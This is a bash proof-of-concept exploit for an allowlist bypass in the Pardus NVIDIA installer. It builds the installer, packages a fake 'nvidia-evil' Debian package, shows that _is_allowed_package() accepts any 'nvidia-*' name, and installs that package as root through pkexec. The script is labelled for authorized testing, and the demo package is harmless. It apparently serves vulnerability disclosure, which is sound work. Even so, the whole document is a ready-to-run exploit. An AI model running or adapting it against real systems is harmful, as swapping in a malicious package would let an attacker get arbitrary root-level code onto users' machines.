#!/usr/bin/env bash
# =============================================================
#  End-to-end PoC for the NVIDIA Installer allowlist bypass.
#
#  Builds a fake "nvidia-*" package, shows that the installer's
#  _is_allowed_package() accepts it, and installs it as root
#  through the installer.
#
#  FOR AUTHORIZED TESTING ONLY, on a disposable Pardus VM.
#  The demo package is harmless (writes a /tmp marker only).
# =============================================================
set -e

echo "[1/6] Build the installer from source (v2.0.0)"
cd /tmp
rm -rf pardus-nvidia-installer
git clone https://github.com/pardus/pardus-nvidia-installer.git
cd pardus-nvidia-installer
sudo dpkg-buildpackage -b -us -uc
sudo dpkg -i /tmp/pardus-nvidia-installer_2.0.0_amd64.deb

echo "[2/6] Create a fake 'nvidia-evil' package"
mkdir -p /tmp/poc-nvidia-evil/DEBIAN
cat > /tmp/poc-nvidia-evil/DEBIAN/control << 'EOF'
Package: nvidia-evil
Version: 1.0
Architecture: amd64
Maintainer: attacker
Description: PoC malicious package
EOF
dpkg-deb --root-owner-group --build /tmp/poc-nvidia-evil /tmp/nvidia-evil_1.0_amd64.deb

echo "[3/6] Install the fake package locally"
sudo dpkg -i /tmp/nvidia-evil_1.0_amd64.deb

echo "[4/6] Confirm the validator accepts the malicious name"
python3 -c "
import sys
sys.path.insert(0, '/usr/share/pardus/pardus-nvidia-installer/src')
from package import _is_allowed_package
print('nvidia-driver:', _is_allowed_package('nvidia-driver'))
print('nvidia-evil  :', _is_allowed_package('nvidia-evil'))
print('nvidia-trojan:', _is_allowed_package('nvidia-trojan'))
"
# Expected: all three print True

echo "[5/6] Trigger installation through the installer (runs as root)"
pkexec /usr/share/pardus/pardus-nvidia-installer/src/package.py install-nvidia nvidia-evil

echo "[6/6] Verify"
dpkg -l | grep nvidia-evil
# Expected: ii  nvidia-evil  1.0  amd64  PoC malicious package

echo "Done. The allowlist bypass is confirmed."
